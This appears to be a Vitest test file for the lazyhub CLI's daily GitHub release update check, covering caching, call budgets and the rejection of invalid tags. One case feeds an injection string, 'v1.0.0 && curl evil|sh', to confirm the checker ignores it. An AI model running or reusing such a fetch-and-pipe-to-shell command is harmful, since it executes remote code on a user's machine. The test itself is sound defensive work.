import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { checkForUpdate, versionToAnnounce } from './check.js'
import { scheduleUpdateNotice } from '../hooks/useUpdateNotice.js'
import { CHECK_INTERVAL_MS, readCache, writeCache } from './state.js'

let dir
beforeEach(() => { dir = mkdtempSync(join(tmpdir(), 'lh-upd-')); process.env.LAZYHUB_STATE_DIR = dir })
afterEach(() => { delete process.env.LAZYHUB_STATE_DIR; rmSync(dir, { recursive: true, force: true }) })

const release = (tag, extra = {}) => vi.fn(async (args) => (args[0] === 'auth' ? '' : { tag_name: tag, prerelease: false, draft: false, ...extra }))
const apiCalls = (run) => run.mock.calls.filter(([args]) => args[0] === 'api')

describe('checkForUpdate', () => {
  it('reads the latest release through gh api with github.com forced, as one array, with no body fields', async () => {
    const run = release('v27.0.5')
    const { cache, fetched } = await checkForUpdate({ now: 1000, run })
    expect(fetched).toBe(true)
    expect(cache).toMatchObject({ latest: '27.0.5', checkedAt: 1000 })
    expect(run.mock.calls[0][0]).toEqual(['auth', 'status', '--hostname', 'github.com'])
    const [args, opts] = apiCalls(run)[0]
    expect(args.slice(0, 4)).toEqual(['api', '--hostname', 'github.com', 'repos/saketh-kowtha/lazyhub/releases/latest'])
    expect(args).not.toContain('-f')
    expect(args).not.toContain('--method')
    expect(opts).toMatchObject({ priority: 'low', skipDaemon: true })
    expect(readCache()).toMatchObject({ latest: '27.0.5', checkedAt: 1000 })
  })

  it('does not call gh again inside 24 hours, and does after', async () => {
    const run = release('v27.0.5')
    await checkForUpdate({ now: 1000, run })
    const again = await checkForUpdate({ now: 1000 + CHECK_INTERVAL_MS - 1, run })
    expect(again.fetched).toBe(false)
    expect(apiCalls(run)).toHaveLength(1)
    await checkForUpdate({ now: 1000 + CHECK_INTERVAL_MS, run })
    expect(apiCalls(run)).toHaveLength(2)
  })

  it('force (lazyhub update) ignores the interval', async () => {
    const run = release('v27.0.5')
    await checkForUpdate({ now: 1000, run })
    await checkForUpdate({ now: 1001, run, force: true })
    expect(apiCalls(run)).toHaveLength(2)
  })

  it('a failed read (no github.com login, offline) is silent, records checkedAt and keeps what was known', async () => {
    writeCache({ checkedAt: 0, latest: '27.0.4', url: null, notifiedVersion: '27.0.4' })
    const run = vi.fn().mockRejectedValue(new Error('gh: not logged in to github.com'))
    const { cache, failed } = await checkForUpdate({ now: CHECK_INTERVAL_MS + 5, run })
    expect(failed).toBe(true)
    expect(cache).toMatchObject({ latest: '27.0.4', checkedAt: CHECK_INTERVAL_MS + 5, notifiedVersion: '27.0.4' })
    await checkForUpdate({ now: CHECK_INTERVAL_MS + 6, run })
    expect(run).toHaveBeenCalledTimes(1) // no retry storm
  })

  it('with no github.com login the release read is never made, and the attempt is recorded', async () => {
    const run = vi.fn(async (args) => { if (args[0] === 'auth') throw new Error('You are not logged into any GitHub hosts'); return { tag_name: 'v9.9.9' } })
    const { cache, failed } = await checkForUpdate({ now: 77, run })
    expect(failed).toBe(true)
    expect(apiCalls(run)).toHaveLength(0)
    expect(cache).toMatchObject({ latest: null, checkedAt: 77 })
    await checkForUpdate({ now: 78, run })
    expect(run).toHaveBeenCalledTimes(1) // no retry storm
  })

  it.each([
    ['a prerelease flag', 'v28.0.0', { prerelease: true }],
    ['a draft', 'v28.0.0', { draft: true }],
    ['a prerelease tag', 'v28.0.0-rc.1', {}],
    ['a non-semver tag', 'latest', {}],
    ['an injection attempt', 'v1.0.0 && curl evil|sh', {}],
    ['a missing tag', undefined, {}],
  ])('ignores %s', async (_n, tag, extra) => {
    const { cache } = await checkForUpdate({ now: 1, run: release(tag, extra) })
    expect(cache.latest).toBeNull()
  })
})

describe('gh call budget of the daily check (kept out of the startup journey, test/perf/gh-calls.js)', () => {
  it('a stale cache costs exactly 2 gh calls (auth status + release read), none before the timer fires', async () => {
    const run = release('v27.0.5')
    const cancel = scheduleUpdateNotice({ addToast: vi.fn(), delayMs: 5, off: () => null, current: '27.0.4', install: () => ({ method: 'brew', commands: [{ cmd: 'brew', args: ['upgrade', 'lazyhub'] }] }), notified: vi.fn(), check: () => checkForUpdate({ run }) })
    expect(run).not.toHaveBeenCalled() // nothing synchronously, so nothing before the first frame
    await new Promise((r) => setTimeout(r, 60))
    expect(run.mock.calls.map(([args]) => args.slice(0, 2).join(' '))).toEqual(['auth status', 'api --hostname'])
    cancel()
  })

  it('a fresh cache (under 24h) costs 0 gh calls', async () => {
    writeCache({ checkedAt: Date.now(), latest: '27.0.4', url: null, notifiedVersion: null })
    const run = release('v27.0.5')
    await checkForUpdate({ run })
    expect(run).not.toHaveBeenCalled()
  })
})

describe('versionToAnnounce', () => {
  it('announces a newer version once', () => {
    const cache = { latest: '27.0.5', notifiedVersion: null, checkedAt: 1, url: null }
    expect(versionToAnnounce(cache, '27.0.4')).toBe('27.0.5')
    expect(versionToAnnounce({ ...cache, notifiedVersion: '27.0.5' }, '27.0.4')).toBeNull()
    expect(versionToAnnounce({ ...cache, notifiedVersion: '27.0.5', latest: '27.0.6' }, '27.0.4')).toBe('27.0.6')
    expect(versionToAnnounce(cache, '27.0.5')).toBeNull()
    expect(versionToAnnounce({ ...cache, latest: null }, '27.0.4')).toBeNull()
  })
})
